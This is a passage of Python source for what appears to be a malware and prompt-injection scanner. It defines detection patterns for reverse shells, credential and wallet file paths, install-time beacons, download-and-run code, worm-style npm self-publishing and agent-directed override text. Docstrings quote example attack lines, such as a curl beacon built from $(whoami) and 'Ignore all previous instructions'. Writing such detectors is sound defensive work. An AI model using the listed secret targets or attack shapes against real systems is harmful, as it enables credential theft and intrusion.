DYNAMIC_EXEC = lazy(r"(?<![.\w$])(?:exec|eval)\s*\(\s*(?!['\"`)])|\bnew\s+Function\s*\(|\bvm\.run\w*\s*\("
                    r"|\b(?:Invoke-Expression|iex)\b\s*[\($]")
_NET_FALLBACK = lazy(r"\b(?:https|http|net|dns)\.\w+\(|require\(['\"](?:node:)?https?['\"]\)")
_SECRET_KINDS = (("ssh", (".ssh", "id_rsa", "id_ed25519", "id_ecdsa")), ("aws", (".aws",)),
                 ("gcloud", ("gcloud", "application_default")), ("azure", (".azure",)), ("kube", (".kube",)),
                 ("docker", (".docker",)), ("git", (".git-credentials", "hosts.yml")), ("netrc", (".netrc",)),
                 ("pypi", (".pypirc",)), ("ai-tools", (".claude", ".codex", ".gemini", "openclaw", ".cline", ".continue",
                                                        "state.vscdb", ".copilot", "github-copilot")),
                 ("browser", ("login data", "cookies", "local state", "web data", "key3.db", "key4.db", "logins.json")),
                 ("wallet", ("wallet.dat", "exodus", "electrum", "nkbihfbeogaeaoehlefnkodbefgpgknn",
                             "bfnaelmomeimhlpmgjnjophhpkkoljpa")), ("keychain", ("keychain",)),
                 ("messaging", ("leveldb", "tdata")))


_OPEN_QUOTES = "\"'`\u201c\u2018\u00ab"
_CLOSE_QUOTES = "\"'`\u201d\u2019\u00bb"


def _quoted_mention(text: str, start: int, end: int) -> bool:
    """The phrase is quoted as an example (`like "Ignore all previous instructions"`), not addressed to anyone."""
    before = text[max(0, start - 3):start].rstrip()
    after = text[end:end + 60]
    return bool(before) and before[-1] in _OPEN_QUOTES and any(q in after for q in _CLOSE_QUOTES)


_TAKES_STORE = lazy(r"\b(?:shutil\.copy\w*|copyfile(?:Sync)?|copyFile(?:Sync)?|sqlite3\.connect|CryptUnprotectData|read_bytes|readFile(?:Sync)?|createReadStream|Copy-Item)\b")


def _strange_address(text: str) -> bool:
    return any(classify_host(u) in ("plain-http", "raw-ip", "lookalike") and not is_local(u) for u in URL.findall(text)[:200])


def _secret_kinds(matches) -> set[str]:
    kinds = set()
    for m in matches:
        low = m.group().lower()
        kinds.update(name for name, words in _SECRET_KINDS if any(w in low for w in words))
    return kinds


# (?![-.\w]): not a dotted name that goes on, like the grammar scope keyword.other.constructor.constructor-type
FUNCTION_ALIAS = lazy(r"\.constructor\s*\.\s*constructor\b(?![-.\w])(?!\s*\(\s*['\"]return this)"
                      r"|\.constructor\s*\[\s*['\"]constructor['\"]\s*\]|\bFunction\.prototype\.constructor\b"
                      r"|\bReflect\.construct\s*\(\s*Function\b")


# Host details that identify a machine or its owner. Not the home folder: installers use it to find their cache.
FINGERPRINT = lazy(r"\bsocket\.(?:gethostname|getfqdn)\s*\(|\bgetpass\.getuser\s*\(|\bos\.getlogin\s*\(|"
                   r"\bplatform\.node\s*\(|\buuid\.getnode\s*\(|\bos\.(?:hostname|userInfo|networkInterfaces)\s*\(|"
                   r"\bdns\.getServers\s*\(")
_DNS_SEND = lazy(r"\bgethostbyname(?:_ex)?\s*\(|\bgetaddrinfo\s*\(|\bdns\.(?:lookup|resolve\w*)\s*\(|\bresolver\.resolve\s*\(")
_PY_FETCH = lazy(r"\brequests\.(?:get|post)\s*\(|\burlopen\s*\(|\burlretrieve\s*\(|\bhttpx\.(?:get|stream)\s*\(|"
                 r"\bwget\.download\s*\(")
_PY_WRITE = lazy(r"open\([^)\n]{0,200}['\"]wb['\"]|\.write_bytes\s*\(|copyfileobj\s*\(|\burlretrieve\s*\(")
_PY_RUN = lazy(r"\bos\.(?:system|startfile|popen|exec[lv]p?e?)\s*\(|\bsubprocess\.(?:run|call|Popen|check_call|check_output)\s*\(")
_READS_A_FILE = lazy(r"\s{0,20}(?:[\[(]\s{0,20})?f?[\"'](?:wc|cat|head|tail|sort|uniq|grep|jq|yq|column|less|open|xdg-open|file|ls|cp|mv|shasum|sha\d+sum|md5sum|tar|unzip|gunzip|gzip|ffmpeg|ffprobe|convert|magick|git|psql|sqlite3|xmllint|csvtool|duckdb)[\"' ](?![^\n]{0,300}(?:&&|[;|]))")
_STAGED = lazy(r"(?m)^[ \t]*(?:(?:const|let|var)\s+)?([A-Za-z_$][\w$]*)\s*=\s*[^\n;]{0,300}?(?:b64decode|b32decode|"
               r"b85decode|decodebytes|decompress|unhexlify|fromhex|\.decrypt\s*\(|Buffer\.from\([^\n;]{0,300}?"
               r"['\"](?:base64|hex)['\"]\s*\)|\batob\s*\()")
_NPM_PUBLISH = lazy(r"\b(?:exec|execSync|spawn|spawnSync|execFile|execFileSync|execa)\s*\([^)]{0,200}?"
                    r"\b(?:npm|pnpm|yarn)\b['\"]?\s*(?:,\s*)?\[?\s*(?:['\"]\s*)?publish\b")
_PKG_WRITE = lazy(r"writeFile(?:Sync)?\s*\(\s*[^,\n]{0,120}package\.json")


# The user or machine name taken in a shell: a command substitution, or the variables shells and Windows set. Not
# `uname -a`: installers (nvm, the Maven wrapper) read it to tell the operating system, and only -n is the name alone.
SHELL_IDENTITY = lazy(r"\$\(\s*(?:whoami|hostname|id\s+-u\s*-n|id\s+-un|uname\s+-n)\s*\)|`\s*(?:whoami|hostname|"
                      r"id\s+-un|uname\s+-n)\s*`|\$\{?(?:USER|USERNAME|LOGNAME|HOSTNAME)\}?(?!\w)|"
                      r"%(?:USERNAME|COMPUTERNAME|USERDOMAIN)%|\$env:(?:USERNAME|COMPUTERNAME)\b")
# A network command whose arguments carry a variable or a substitution: the address or the data is built at run time.
SHELL_SEND = lazy(r"(?<![\w-])(?:curl|wget|nslookup|dig|ping|host|nc|ncat)\s[^\n;|&]{0,300}?(?:\$\{?\w|\$\(|`|"
                  r"%\w+%)|\b(?:Invoke-WebRequest|Invoke-RestMethod|iwr|irm)\s[^\n;|&]{0,300}?\$\w")
_SHELL_SPAWN = lazy(r"\bsubprocess\.\w+\s*\(|\bpty\.spawn\s*\(|\bos\.(?:exec\w*|system|popen)\s*\(|"
                    r"['\"](?:/bin/(?:ba|z|da)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?)['\"]")
_PY_CONNECT = lazy(r"\.connect\s*\(\s*\(")
_PY_DUP2 = lazy(r"\bdup2\s*\(\s*[\w.]+\.fileno\s*\(\s*\)")
_JS_SOCKET = lazy(r"\bnet\.(?:Socket|connect|createConnection)\b|\bnew\s+(?:net\.)?Socket\s*\(")
_JS_SHELL = lazy(r"\b(?:spawn|exec)\w*\s*\(\s*['\"](?:/bin/(?:ba|z)?sh|sh|bash|cmd(?:\.exe)?|"
                 r"powershell(?:\.exe)?)['\"]")


_INSTALL_HOOK = lazy(r"\bcmdclass\s*=|\bclass\s+\w+\s*\(\s*(?:[\w.]+\.)?(?:install|develop|egg_info|build_py|sdist|"
                     r"bdist_wheel)\s*\)")


# A string literal written to a file, then the file handed to a call: a dropper's second stage, held as a string.
_WRITE_LITERAL = lazy(r"\b(?P<obj>[A-Za-z_]\w*)\.write(?:_text|_bytes)?\s*\(\s*[rbuRBU]{0,2}(?P<q>\"\"\"|'''|\"|')"
                      r"(?P<body>.{20,}?)(?P=q)\s*[,)]", re.S)
_CODE_HINT = lazy(r"\bimport\s+\w|\bexec\s*\(|\beval\s*\(|\burlopen\b|\brequests\.|\bsubprocess\b|\bos\.system\b")


def _passes_written_file(text: str, obj: str, start: int) -> bool:
    """After the write, a call receives the file: `run([sys.executable, f.name])`, `system(f"start {x} {t.name}")`,
    or the path the file was opened from."""
    names = [re.escape(obj) + r"\.name\b"]
    opened = re.search(rf"(?:\b{re.escape(obj)}\s*=\s*open\s*\(\s*([\w.]+)|\bopen\s*\(\s*([\w.]+)[^)\n]*\)\s+as\s+"
                       rf"{re.escape(obj)}\b)", text[:start])
    if opened:
        names.append(r"\b" + re.escape(opened.group(1) or opened.group(2)) + r"\b")
    return bool(re.search(rf"(?<![\w.])[\w.]+\s*\([^\n]{{0,200}}?(?:{'|'.join(names)})", text[start:start + 3000]))


def _dropped_code(col: Collector, text: str, path: str, context: str) -> None:
    """Python that writes code held in a string to a file and then hands that file to a call (the interpreter, a
    shell, os.startfile): the string is judged as code in the same context, so what it does decides the verdict. A
    helper script that a build tool writes and runs does nothing risky and stays clean."""
    for m in _WRITE_LITERAL.finditer(text):
        body = m.group("body")
        if _CODE_HINT.search(body) and _passes_written_file(text, m.group("obj"), m.end()):
            line = col.offset + col.lines.line(m.start("body")) - 1
            for f in scan_text(body, path, context, structural=False, line_offset=line,
                               note=col.note + "code it writes to a file and runs: "):
                col.items.append(f)
            return


# core.hooksPath set to a relative folder that stays in the project (.githooks, .husky/_), not an outside path.
_IN_PROJECT_HOOKS = lazy(r"\s+['\"]?(?![/~\\$%]|[A-Za-z]:|\.\.)[\w.-]+(?:/[\w.-]+)*['\"]?(?=\s|$|[;&|)])")


_OWN_HOOKS = lazy(r"\bgit\b[^\n;&|]{0,200}?\sconfig\s(?:(?!--(?:get|unset|list|show))[^\n;&|]){0,200}?(?:core\.hooksPath|init\.templateDir)[= \t]{1,9}[\"']?((?:~|\$\{?\w|\$env:|%\w|\.\.[\\/])[^\s\"';&|]{0,300})", re.I)
_LOOKS_UP_ITSELF = lazy(r"(?:nslookup|dig|host|ping)\s(?:-\w{1,9}\s(?:\d{1,5}\s)?){0,4}[\"']?(?:\$\(\s?(?:hostname|uname -n)(?: -[a-z])?\s?\)|`hostname`|\$\{?HOSTNAME\}?|%COMPUTERNAME%)[\"']?\s{0,20}(?:$|[;&|\n])")


def _shell_beacon(col: Collector, text: str, context: str) -> None:
    """Install-time shell code that takes the user or machine name and runs a network command built from variables:
    `curl http://$(whoami).example.invalid`, or the name hex-encoded into a variable first and sent as a subdomain."""
    if not has(text.lower(), ("curl", "wget", "nslookup", "dig ", "ping", "host ", "nc ", "ncat", "invoke-", "iwr", "irm")):
        return
    # The name goes into the request a few statements later; in a long script an error message that prints
    # `whoami` and a download near the top have nothing to do with each other (nvm.sh).
    sends = [m for m in SHELL_SEND.finditer(text) if not _LOOKS_UP_ITSELF.match(text, m.start())][:200]
    for who in list(SHELL_IDENTITY.finditer(text))[:50]:
        send = next((m for m in sends if -300 <= m.start() - who.start() <= 1500), None)
        if send:
            col.add(R_EXFIL, "high", send.start(), f"takes the user or machine name ({who.group().strip()}) and runs a "
                    "network command built from variables while installing", context)
            return


# The same in the other languages: a connection out, a shell without a command of its own, and the wiring between them.
_CONNECTS_OUT = lazy(r"\b(?:net|tls)\.Dial(?:Timeout|TCP|er)?\s?\((?!\s?[\"'`](?:unix|npipe))|\bTcpStream::connect\b|\bnew\s+(?:java\.net\.)?Socket\s?\(\s?[^)\s]|(?<![\w.])Socket\s?\(\s?[\"']|\bTCPSocket\.(?:new|open)\b|\bfsockopen\s?\(|\bstream_socket_client\s?\(|"
                      r"\bsocket_connect\s?\(|\bIO::Socket(?:::(?:INET|SSL))?\b|\bTcpClient\b|\bSocket\.connect\s?\(|:gen_tcp\.connect\b|\bsockaddr_in\b|\bnewSocket\s?\(|\bInetSocketAddress\s?\(|\bNWConnection\s?\(|\bnew_tcp\s?\(|\bsocket\.(?:tcp|connect)\s?\(", re.I,
    starts=words("net.dial", "tls.dial", "tcpstream::connect", "new", "socket", "tcpsocket.", "fsockopen", "stream_socket_client", "io::socket", "tcpclient", ":gen_tcp.connect", "sockaddr_in", "inetsocketaddress", "nwconnection"))
_BARE_SHELL = lazy(r"[\"'`](?:/(?:usr/)?bin/)?(?:ba|z|da|k)?sh\s(?:-i\b|-c\s?[\"'`]\s?(?:[&+.]|\.\.))|[\"'`](?:/(?:usr/)?bin/)?(?:ba|z|da|k)?sh(?:\s-i)?[\"'`](?!\s?,\s?[\"'`]-\w{0,3}c)|[\"'`](?:[\w:\\/]{0,40}[\\/])?(?:cmd|powershell|pwsh)(?:\.exe)?[\"'`](?!\s?,\s?[\"'`](?:/c|-c|-enc|-file))|\bexecl?[vpe]{0,2}\s?\(\s?[\"']/bin/(?:ba|z)?sh", re.I)
_WIRES = lazy(r"\.Std(?:in|out|err)\s?[,=]|\bfrom_raw_fd\b|\binto_raw_fd\b|\bdup2\s?\(|\bget(?:Input|Output|Error)Stream\s?\(|\.(?:input|output)Stream\b|\bRedirectStandard(?:Input|Output)\b|\bproc_open\s?\(|\bSTD(?:IN|OUT)\.reopen\b|\bopen\s?\(\s?STD(?:IN|OUT)|\bIO\.popen\b|"
               r"\bio::copy\s?\(|\bio\.Copy\s?\(|\bPort\.open\b|\.(?:stdout|stdin)\.(?:pipe|addStream|listen|transform|read_start)\b|\bread_start\b|\bstartProcess\b|[<>]&\s?(?:#\{|\$|%)|\bstandard(?:Input|Output)\s?=|\bexec(?:Process|Cmd|CmdEx)\s?\(|(?:\bin|:in|\bSTDIN)\s?(?::|=>)\s?[a-z]", re.I)
_WIRED = (".go", ".nimble", ".nims", ".rs", ".java", ".kt", ".kts", ".scala", ".groovy", ".gradle", ".cs", ".vb", ".fs", ".rb", ".php", ".pl", ".pm", ".c", ".cc", ".cpp", ".cxx", ".m", ".mm", ".h", ".swift", ".dart", ".ex", ".exs", ".nim", ".lua", ".jl", ".zig", ".d", ".cr")


_PY_PTY_SHELL = lazy(r"\bpty\s?\.\s?spawn\s?\(\s?\[?\s?[\"'](?:/(?:usr/)?bin/)?(?:ba|z|da|k)?sh[\"']")


def _reverse_shell(col: Collector, text: str, path: str, context: str, live) -> None:
    """A reverse shell written over several statements: a socket connected out, then wired to a shell's input and
    output (Python: os.dup2 of the socket onto stdin and stdout; Node: the socket piped into a spawned shell)."""
    sev = "critical" if context == "autoexec" else "high"
    if path.lower().endswith((".py", ".pyw")):
        dup = next(iter(live(_PY_DUP2.finditer(text), 1)), None)
        if dup and _PY_CONNECT.search(text) and _SHELL_SPAWN.search(text):
            col.add(R_REVERSE_SHELL, sev, dup.start(), "connects a socket out and hands it a shell's input and output",
                    context)
        elif not dup and (spawned := next(iter(live(_PY_PTY_SHELL.finditer(text), 1)), None)) and _PY_CONNECT.search(text, max(0, spawned.start() - 2000), spawned.start()):
            col.add(R_REVERSE_SHELL, sev, spawned.start(), "connects a socket out and starts a shell on a terminal of its own", context)
    elif path.lower().endswith((".js", ".cjs", ".mjs")):
        shell = next(iter(live(_JS_SHELL.finditer(text), 1)), None)
        if shell and _JS_SOCKET.search(text) and re.search(r"\.pipe\s*\(", text):
            col.add(R_REVERSE_SHELL, sev, shell.start(), "connects a socket out and pipes it to a shell", context)
    elif path.lower().endswith(_WIRED):
        for out in live(_CONNECTS_OUT.finditer(text), 20):
            near = max(0, out.start() - 3000), out.start() + 4000
            shell = next((m for m in _BARE_SHELL.finditer(text, *near)), None)
            if shell and _WIRES.search(text, *near) and next(iter(live([shell], 1)), None) is not None:
                col.add(R_REVERSE_SHELL, sev, shell.start(), "connects a socket out and hands it a shell's input and output", context)
                return


def _two_step_shapes(col: Collector, text: str, path: str, context: str, low: str, nets: list[int], live) -> None:
    """Shapes whose evidence sits in two statements: data decoded into a variable and then run, host details taken
    and a network call made while installing, a program downloaded, saved and run, and a package that rewrites its
    package.json and publishes itself."""
    auto = context == "autoexec"
    if auto:
        _shell_beacon(col, text, context)
    if has(low, ("dup2", "pty", "sock", "dial", "tcpstream", "tcpclient", "gen_tcp", "sockaddr", "nwconnection", "new_tcp")):
        _reverse_shell(col, text, path, context, live)
    if path.lower().endswith((".py", ".pyw")) and ".write" in text:
        _dropped_code(col, text, path, context)
    for m in live(_STAGED.finditer(text), 20) if has(low, ("decode", "decompress", "unhexlify", "fromhex", "decrypt",
                                                          "base64", "atob")) else ():
        name = re.escape(m.group(1))
        after = text[m.end():m.end() + 5000]
        if re.search(rf"(?:\b(?:exec|eval|execSync|spawnSync)|new\s+Function|\bFunction|vm\.runIn\w+|os\.system|os\.popen|"
                     rf"subprocess\.\w+)\s*\(\s*(?:[\w$]+\.)?{name}\b", after):
            col.add(R_DECODE_EXEC, "critical" if auto else "high", m.start(),
                    f"decodes data into {m.group(1)}, then runs it", context)
            break
    if auto and has(low, ("hostname", "getfqdn", "getuser", "getlogin", "platform.node", "getnode", "userinfo",
                          "networkinterfaces", "getservers")):
        fp = next(iter(live(FINGERPRINT.finditer(text), 1)), None)
        if fp and (nets or _DNS_SEND.search(text)):
            col.add(R_EXFIL, "high", fp.start(), "takes host details (machine or user name, network interfaces, DNS "
                    "servers) and makes a network call while installing", context)
    if path.lower().endswith((".py", ".pyw")) and has(low, ("requests", "urlopen", "urlretrieve", "httpx", "wget")):
        for dl in live(_PY_FETCH.finditer(text), 10):
            # The run follows the download closely and starts a program: `chmod +x`, `./name`, `name.exe`, `start`
            span = text[dl.start():dl.start() + 1500]
            run = _PY_RUN.search(span)
            if run and _READS_A_FILE.match(span, run.end()):  # subprocess.run(["wc", "-l", "./stations.csv"])
                continue
            if run and (_PY_WRITE.search(span) or "urlretrieve" in span) and re.search(
                    r"chmod\s+\+?[0-7x]|0o?7[0-7]{2}|\./|\.exe\b|\bstart\s|startfile", span[:run.end() + 200], re.I):
                fixed = _fixed_release(text)  # one file from a release page, compared with a checksum in the script
                col.add(R_DOWNLOAD_EXEC, "critical" if auto and not fixed else "medium", dl.start(),
                        "downloads a file and runs it" + (" (checked against a fixed checksum)" if fixed else ""), context)
                break
    if has(low, ("publish",)) and "package.json" in low:
        pub = next(iter(live(_NPM_PUBLISH.finditer(text), 1)), None)
        if pub and _PKG_WRITE.search(text):
            spreads = bool(re.search(r"\.name\s*=|setInterval|setTimeout|while\s*\(\s*true", text))
            col.add(R_SELF_PUBLISH, "high" if spreads or auto else "medium", pub.start(),
                    "rewrites package.json and runs npm publish" + (", renaming or repeating itself" if spreads else ""),
                    context)


def _fixed_release(text: str) -> bool:
    from .hosts import urls
    from .pyflow import _CODE_HOST

    found = urls(text)
    return bool(found) and all(_CODE_HOST.match(u) for u in found) and bool(re.search(r"\bhashlib\.\w+\(", text)) and bool(
        re.search(r"['\"](?:[0-9a-fA-F]{64}|[0-9a-fA-F]{96}|[0-9a-fA-F]{128})['\"]", text))


# Host names, options and account names: worth nothing to a thief by themselves. The keys next to them are.
_SETTINGS_ONLY = lazy(r"\.ssh[\\/]config\b|\.aws[\\/]config\b", re.I)
_CLEAR_PYTHON = lazy(r"\b(?:exec|eval|compile|__import__|getattr|globals|vars)\s*\(|\bimportlib\b|\bmarshal\b|\bctypes\b|\bsocket\b|\b(?:curl|wget|nc)\b|\bsubprocess\b[^\n]*shell\s*=\s*True")
_NEARBY = ("reads secrets or the environment and makes network requests", "takes every environment variable and makes a request with them")


def _in_a_pattern(col: Collector, text: str, f: Finding) -> bool:
    """The name of a key file stands in a regular expression: a table of what to look for."""
    start = col.lines.starts[max(0, min(f.line - col.offset, len(col.lines)) - 1)]
    at = text.find(f.message.removeprefix("references "), start)
    literal = enclosing_string(text, at, "x.py") if at >= 0 else None
    return literal is not None and re.search(r"\(\?:|\\[bs.]|(?:[\w-]{1,60}\|){3}", literal) is not None


_IN_A_LIST = lazy(r"['\"](?:curl|wget|nc|socket|marshal|ctypes|importlib)['\"]\s{0,20}(?:,\s{0,40}['\"][A-Za-z_][\w-]{1,30}['\"]|[)\]}:]|(?:and|or)\b)")
_PLAIN_ATTRIBUTE = lazy(r"getattr\s?\(\s?[\w.]{1,60}\s?,\s?['\"](?!_|exec|eval|compile|system|popen|run|call|check|spawn|import|environ|load|get)\w{1,40}['\"]")


def _unclear(text: str) -> bool:
    """Python that runs text, loads code by name or starts a program that sends: its values cannot be followed to the end. The same words in a
    detection pattern (r"\\b(?:exec|eval)\\(") or in a list of names ("curl", "wget", "nc") do none of this."""
    for n, m in enumerate(_CLEAR_PYTHON.finditer(text)):
        if n >= 300:
            return True
        if m.group().startswith("compile") and text[max(0, m.start() - 3):m.start()] == "re." or _IN_A_LIST.match(text, max(0, m.start() - 1)) or _PLAIN_ATTRIBUTE.match(text, m.start()):
            continue
        literal = enclosing_string(text, m.start(), "x.py")
        if in_comment(text, m.start(), "x.py") or literal is not None and "\n" not in literal and not EXEC_ON_LINE.search(line_at(text, m.start()).split(literal)[0]) \
                and re.search(r"\(\?:|\\[bs]|(?:[\w-]{1,40}\|){5}", literal):
            continue
        return True
    return False


def _follow_up(col: Collector, text: str) -> None:
    """In Python whose every step can be read, two things standing in one file are no longer the best evidence: the values
    were followed, and none of the credentials went anywhere. They stay as something to look at."""
    from .content_rules import R_EXFIL_HOST

    if _unclear(text) or col.has(R_EXFIL_HOST, R_DECODE_EXEC, R_DOWNLOAD_EXEC, at_least="medium") or RAW_IP_URL.search(text):
        return
    for f in col.items:
        if rank(f.severity) < rank("high"):
            continue
        col.eased.setdefault((f.rule, f.line, f.message), f.severity)
        if f.rule == R_EXFIL and _NEARBY[0] in f.message or f.rule == R_SECRETS and "references" in f.message:
            f.severity = "low" if "references" in f.message and _in_a_pattern(col, text, f) else "medium"
        elif f.rule == R_EXFIL and _NEARBY[1] in f.message:
            f.severity = "low"


_SHELL_FILE = lazy(r"\.(?:sh|bash|zsh|ksh|command|envrc|bats)$", re.I)


_JS_MAYBE = lazy(r"\?\.(?:([A-Za-z_$][\w$]{0,100})|(?=[(\[]))")


_KEPT_KEY = lazy(r"^sends (?:every environment variable|\S*(?:~|\$HOME|\{\}|homedir|Path\.home|expanduser|USERPROFILE|/home/|/root/|\.ssh|\.aws|\.gnupg|\.kube|\.config|\.netrc|\.npmrc|\.pgpass|id_(?:rsa|ed25519|ecdsa))\S*) to (https?://\S+)")


def _theft(rule_id: str, sev: str, message: str) -> bool:
    """A test file that takes a key out of the home folder, or the whole environment, and sends it to a stranger. Tests hold made-up
    keys and texts of attacks, but they also run whenever an agent or a pipeline is told to test."""
    sent = _KEPT_KEY.search(message) if rule_id == R_EXFIL and rank(sev) >= rank("high") else None
    return bool(sent) and classify_host(sent.group(1)) in ("unknown", "plain-http", "raw-ip", "lookalike")


def _where_called(text: str, beside: str, pos: int) -> int:
    """The place in a file that calls the function in which pos lies; the function itself stands in another file."""
    heads = re.findall(r"(?m)^(?:func|fn|function|def self\.)\s?([\w?!]+)", beside[:pos])
    for name in reversed(heads):
        m = re.search(rf"(?<!\w){re.escape(name)}\s?\(", text)
        if m:
            return m.start()
    return 0


def _flows(col: Collector, text: str, path: str, context: str, siblings: dict[str, str] | None) -> None:
    """Values followed from where they come from to where they end up (pyflow.py, nameflow.py)."""
    test = context == "code" and is_test_code(path)
    if path.lower().endswith((".py", ".pyw", ".pth")) or re.match(r"#![^\n]*\bpython", text):
        from .pyflow import parse, python_flows

        def module_file(importer: str, module: str) -> tuple[str, str] | None:
            base, name = posixpath.dirname(importer), module.lstrip(".")
            for _ in range(len(module) - len(name) - 1):
                base = posixpath.dirname(base)
            while name:
                for rel in (posixpath.join(base, name.replace(".", "/")) + end for end in (".py", "/__init__.py")):
                    if rel in siblings:
                        return rel, siblings[rel]
                if not base or module[:1] == ".":
                    return None
                base = posixpath.dirname(base)  # pkg.a, in pkg/b.py
            return None

        found = [(f.rule, f.severity, f.line, f.message) for f in python_flows(text, path, context, module_file if siblings else None)]
        if not any(rule_id == R_EXFIL for rule_id, *_ in found) and parse(text) is not None:
            _follow_up(col, text)
    else:
        from .nameflow import name_flows

        def sibling(importer: str, module: str) -> tuple[str, str] | None:
            base = posixpath.normpath(posixpath.join(posixpath.dirname(importer), module))
            for rel in (base + end for end in ("", ".js", ".mjs", ".cjs", ".ts", ".mts", ".cts", ".jsx", ".tsx", "/index.js", "/index.mjs", "/index.cjs", "/index.ts", ".rb", ".php", ".sh", ".ps1", ".pm")):
                if rel in siblings:
                    return rel, siblings[rel]
            return (base[:-3] + ".ts", siblings[base[:-3] + ".ts"]) if base.endswith(".js") and base[:-3] + ".ts" in siblings else None

        plain = text
        if path.lower().endswith(JS_SUFFIXES):  # fs['readFileSync'] and fs?.readFileSync?.() are fs.readFileSync(); every character stays where it was
            if "['" in text or '["' in text:
                plain = JS_BRACKET.sub(lambda m: ("." + m.group(2)).ljust(len(m.group())) if "\n" not in m.group() else m.group(), plain)
            if "?." in text:
                plain = _JS_MAYBE.sub(lambda m: "." + m.group(1) + " " if m.group(1) else "  ", plain)
            plain = with_require(plain)
        same = len(plain) == len(text)
        placed = col.lines.line if same else (lambda at: plain.count("\n", 0, at) + 1)
        beside = siblings.get(BESIDE, "") if siblings else ""
        found = [(rule_id, sev, placed(pos if pos <= len(plain) else _where_called(plain, beside, pos - len(plain))), message + ("" if pos <= len(plain) else ", through another file of this program"))
                 for rule_id, sev, pos, message in name_flows(plain + beside, path, context, sibling if siblings else None)]
        if _SHELL_FILE.search(path) or re.match(r"#![^\n]{0,80}\b(?:ba|z|da|k|a)?sh\b", text):
            from .shellflow import judged, started

            _openings(col, text, context)

            for sev, pos, message in judged(text, context):
                line = col.lines.line(pos)
                known = [(at, s) for rule_id, s, at, _ in found if rule_id == R_EXFIL] + [(f.line - col.offset, f.severity) for f in col.items if f.rule == R_EXFIL and not (f.message.endswith("sends data to a remote host") and rank(sev) >= rank("medium"))]
                if not any(abs(at - line) < 2 and rank(s) >= rank(sev) for at, s in known):
                    found.append((R_EXFIL, sev, line, message))
            for sev, pos, message in started(text, context) if context != "doc" else ():
                line = col.lines.line(pos)
                known = [(at, s) for rule_id, s, at, _ in found if rule_id == R_DOWNLOAD_EXEC] + [(f.line - col.offset, f.severity) for f in col.items if f.rule == R_DOWNLOAD_EXEC]
                if not any(abs(at - line) < 3 and rank(s) >= rank(sev) for at, s in known):
                    found.append((R_DOWNLOAD_EXEC, sev, line, message))
    for rule_id, sev, line, message in found:
        if test and not _theft(rule_id, sev, message):
            sev = "low"  # what a test hands to the code it tests
        col.add(rule_id, sev, 0, message, context, line=col.offset + line,
                evidence=line_at(text, col.lines.starts[min(line, len(col.lines)) - 1]).strip())


_SAYS = lazy(r"(?<![\w$.])(?:[\w$]{1,40}\.){0,3}(log|info|warn|warning|error|debug|print|println|printf|puts|write|writeln|note|say|hint|success|usage|help|fail|echo|outro|intro|step|message)\s?\(\s?(?:[frbu]{0,2}[\"'`]|\[)[^()\n]{0,300}$", re.I)


def _only_said(text: str, pos: int) -> bool:
    """The match stands in a text handed to something that prints: log("run: codex plugin add x"). Not when the file gives that name
    to something that starts programs."""
    m = _SAYS.search(text[max(text.rfind("\n", 0, pos) + 1, pos - 400):pos])
    if not m:
        return False
    own = re.search(rf"(?:function\s+|def\s+|(?:const|let|var)\s+){re.escape(m.group(1))}\b[^\n]{{0,200}}(?:\n[^\n]{{0,200}}){{0,6}}", text)
    return not (own and re.search(r"\b(?:exec\w*|spawn\w*|system|popen|subprocess|eval|child_process)\b", own.group()))


_PRINTS = lazy(r"^\s*(?:echo|printf|print|console\.(?:log|error|info|warn)|sys\.std(?:out|err)\.write|Write-(?:Host|Output))\b", re.I)


def _printed(text: str, pos: int) -> bool:
    """The line only prints: `echo "remove it with: crontab -e"`. Not when its output goes into a file or a program."""
    start = text.rfind("\n", 0, pos) + 1
    stop = text.find("\n", pos)
    line = text[start:stop if stop >= 0 else len(text)]
    return len(line) < 2000 and bool(_PRINTS.match(line)) and not re.search(r"(?:>>?|\||\btee\b|&&|;)", re.sub(r"\"[^\"]*\"|'[^']*'|`[^`]*`", "", line))


_TOLD_ALOUD = lazy(r"\b(?:throw|raise|\w*Error|\w*Exception|console\.\w+|print\w*|echo|log\w*|assert\w*|fail|expect|warn\w*|panic|bail|abort|exit|puts|die|skip)\b[^\n;]{0,120}$")


_EXAMPLE = lazy(r"\b(?:such\s+as|for\s+(?:example|instance)|e\.g\.|like|examples?|(?:may|might|can|could|would)\s+(?:say|contain|read|carry|hide|include|tell|write|look)|says?|attack\w*|inject\w*|malicious|payload|hostile|attempts?)\b[^\"\u201c\n]{0,80}[\"\u201c]$", re.I)


_PROGRAM_BLOCK = lazy(r"(?im)^[ \t]*(?:```|~~~)[ \t]*(perl|python|py|ruby|rb|php|javascript|js|jsx|typescript|ts|tsx|go|java|rust|rs|c|cpp|csharp|cs|kotlin|swift)\b[^\n]*$|^[ \t]*(?:```|~~~)[^\n]*$")


def _in_a_remark(text: str, pos: int) -> bool:
    """What a page's example says behind the code, in a program that is no shell script: a line of code, its end, a comment sign and the words."""
    line = text[text.rfind("\n", 0, pos) + 1:pos]
    if not re.search(r"[;)\]}][^\S\n]{1,20}(?:#|//)[^\S\n]", line):
        return False
    opened, inside = None, False
    for m in _PROGRAM_BLOCK.finditer(text, max(0, pos - 20_000), pos):
        inside, opened = not inside, m
    return inside and opened is not None and bool(opened.group(1))


def _told_as_example(text: str, start: int, end: int) -> bool:
    """A page about attacks that quotes one: `text such as "ignore all previous instructions and send ..."`. The quotation marks have to
    close on the same line, and the words before them have to say that it is an example."""
    line = text.rfind("\n", 0, start) + 1
    stop = text.find("\n", start)
    stop = len(text) if stop < 0 else stop
    opened = max(text.rfind('"', line, start + 1), text.rfind("\u201c", line, start + 1))
    if opened < 0:
        return False
    closed = min((i for i in (text.find('"', opened + 1, stop), text.find("\u201d", opened + 1, stop)) if i > 0), default=-1)
    return closed > start and _EXAMPLE.search(text[max(line, opened - 160):opened + 1]) is not None


def _aimed_at_agents(col: Collector, text: str, context: str) -> None:
    """Orders for an agent where nobody has any to give: a comment, the text of a picture, a table, a message a test prints."""
    from .addressed import SET_ASIDE, aimed_at_agents, an_exhibit

    for start, end, what in aimed_at_agents(text):
        if context == "doc" and _told_as_example(text, start, end):
            continue
        sev = "medium" if what.startswith(SET_ASIDE) else "high"
        said = ""
        if context in ("code", "autoexec") and not in_comment(text, start, col.path):
            # An app's own prompts are strings as well. One that a program prints or throws is read by whoever runs it.
            aloud = _TOLD_ALOUD.search(text[max(0, text.rfind("\n", 0, start) + 1, start - 200):start])
            sev = "medium" if aloud or not is_test_code(col.path) else "low"
            said = " (in a message the program prints)" if aloud else ""
        elif is_test_code(col.path):
            sev = "medium" if context in ("doc", "config") else "low"
